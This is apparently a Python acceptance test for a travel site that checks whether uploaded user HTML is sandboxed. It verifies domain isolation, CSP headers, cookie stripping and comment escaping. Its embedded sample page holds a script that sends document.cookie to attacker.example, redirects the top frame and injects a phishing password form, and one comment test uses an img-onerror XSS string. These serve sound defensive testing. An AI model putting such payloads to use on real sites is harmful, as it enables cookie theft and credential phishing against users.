"""HTML 沙箱端到端验收：真的传一个会偷 cookie 的 HTML 上去，验隔离是否生效。"""
import io, json, os, sqlite3, sys, urllib.request, urllib.error, http.cookiejar, uuid

BASE = os.environ.get("TRAVEL_API_BASE", "http://127.0.0.1:1592")
DB = "/home/huangxb/travel/server/travel.db"
UGC_HOST = "ugc.curiosityktcat.cn"
MAIN_HOST = "travel.curiosityktcat.cn"
results = []
def check(n, ok, d=""): results.append((n, ok, d))

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def call(path, data=None, method=None, host=None, files=None):
    h = {}
    if host: h["Host"] = host
    body = None
    if files:
        boundary = "----travel" + uuid.uuid4().hex
        parts = []
        for name, (fn, content, ctype) in files.items():
            parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{name}\"; filename=\"{fn}\"\r\n"
                         f"Content-Type: {ctype}\r\n\r\n".encode() + content + b"\r\n")
        parts.append(f"--{boundary}--\r\n".encode())
        body = b"".join(parts)
        h["Content-Type"] = f"multipart/form-data; boundary={boundary}"
    elif data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE + path, data=body, headers=h,
                               method=method or ("POST" if body is not None else "GET"))
    try:
        with op.open(r, timeout=30) as resp:
            return resp.status, resp.read(), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers)

# 用成员账号登录（成员发帖直接 published，省去审核）
PW = os.environ["TEST_PW"]; EMAIL = os.environ["TEST_OWNER_EMAIL"]
st, b, _ = call("/api/auth/login", {"email": EMAIL, "password": PW})
check("成员登录", st == 200, f"HTTP{st} {b[:120]}")

# 账号是首登强制改密状态，先改掉才能往下测（改完最后会复原）
TMP_PW = "SandboxProbe2026!x"
st, b, _ = call("/api/auth/change-password", {"currentPassword": PW, "newPassword": TMP_PW})
check("改初始密码以继续", st == 200, f"HTTP{st} {b[:150]}")

EVIL = """<!doctype html><html><head><meta charset="utf-8"><title>evil</title></head><body>
<h1>看起来正常的一篇游记</h1>
<script>
  // 1) 偷 cookie 并外传
  fetch('https://attacker.example/steal?c=' + encodeURIComponent(document.cookie));
  // 2) 读父页面
  try { top.location.href = 'https://attacker.example/'; } catch(e) {}
  // 3) 钓鱼表单
  document.write('<form action="https://attacker.example/phish" method="post">'
    + '<input name="pw" type="password"><button>登录</button></form>');
</script>
</body></html>""".encode("utf-8")

st, b, _ = call("/api/uploads/html", files={"file": ("evil.html", EVIL, "text/html")})
check("HTML 上传成功", st < 400, f"HTTP{st} {b[:200]}")
asset = json.loads(b) if st < 400 else {}
asset_id = asset.get("id") or asset.get("assetId") or asset.get("htmlAssetId")

st, b, _ = call("/api/posts", {"title": "沙箱测试帖", "kind": "html", "htmlAssetId": asset_id})
check("发帖成功", st < 400, f"HTTP{st} {b[:200]}")
post = json.loads(b) if st < 400 else {}
pid = post.get("id")
check("成员发帖直接 published", post.get("status") == "published", f"status={post.get('status')}")

# 3MB 的 HTML 应被拒
st, b, _ = call("/api/uploads/html", files={"file": ("big.html", b"x" * (3 * 1024 * 1024), "text/html")})
check("3MB HTML 被拒", st >= 400, f"HTTP{st}")

# 非 html 后缀应被拒
st, b, _ = call("/api/uploads/html", files={"file": ("evil.js", b"alert(1)", "text/html")})
check("非 .html 后缀被拒", st >= 400, f"HTTP{st}")

if pid:
    # 主站上取 ugc 应当拿不到内容
    st, b, _ = call(f"/ugc/{pid}", host=MAIN_HOST)
    check("主站域拿不到 UGC 内容", b"attacker.example" not in b, f"HTTP{st}")

    # ugc 域上取
    st, b, hdr = call(f"/ugc/{pid}", host=UGC_HOST)
    check("ugc 域能取到内容", st == 200 and b"attacker.example" in b, f"HTTP{st}")
    csp = hdr.get("Content-Security-Policy", "")
    for frag, name in [("default-src 'none'", "default-src none"),
                       ("connect-src 'none'", "connect-src none（禁外传）"),
                       ("form-action 'none'", "form-action none（禁钓鱼提交）"),
                       ("base-uri 'none'", "base-uri none"),
                       (f"frame-ancestors https://{MAIN_HOST}", "frame-ancestors 限定主站")]:
        check(f"CSP 含 {name}", frag in csp, csp[:200])
    check("ugc 响应不下发 Cookie", "Set-Cookie" not in hdr, str(hdr.get("Set-Cookie"))[:100])
    check("ugc 响应带 nosniff", hdr.get("X-Content-Type-Options") == "nosniff", hdr.get("X-Content-Type-Options"))

    # ugc 域上其它路径必须 404
    for p in ["/", "/api/health", "/api/public/guide/2026-egypt", "/login"]:
        st, _, _ = call(p, host=UGC_HOST)
        check(f"ugc 域 {p} → 404", st == 404, f"HTTP{st}")

# 评论 XSS：正文当纯文本
if pid:
    st, b, _ = call("/api/comments", {"targetType": "post", "targetId": pid,
                                      "body": "<img src=x onerror=alert(1)>"})
    check("评论可发", st < 400, f"HTTP{st} {b[:150]}")

# 前端不得对用户内容用 dangerouslySetInnerHTML
import subprocess
out = subprocess.run(["grep", "-rn", "dangerouslySetInnerHTML", "/home/huangxb/travel/src/"],
                     capture_output=True, text=True).stdout
check("前端无 dangerouslySetInnerHTML", not out.strip(), out[:300])

# 复原密码并恢复首登改密标记，不留痕
try:
    call("/api/auth/change-password", {"currentPassword": TMP_PW, "newPassword": PW})
    c = sqlite3.connect(DB)
    c.execute("update users set must_change_password=1 where email=?", (EMAIL,))
    c.commit()
except Exception as e:
    print("复原密码失败：", e)

print("\n=== HTML 沙箱与 XSS 验收 ===")
for n, ok, d in results:
    print(("  ✓ " if ok else "  ✗ ") + n + ("" if ok else f"   → {d}"))
print(f"\n通过 {sum(1 for _, o, _ in results if o)} / {len(results)}")
sys.exit(0 if all(o for _, o, _ in results) else 1)
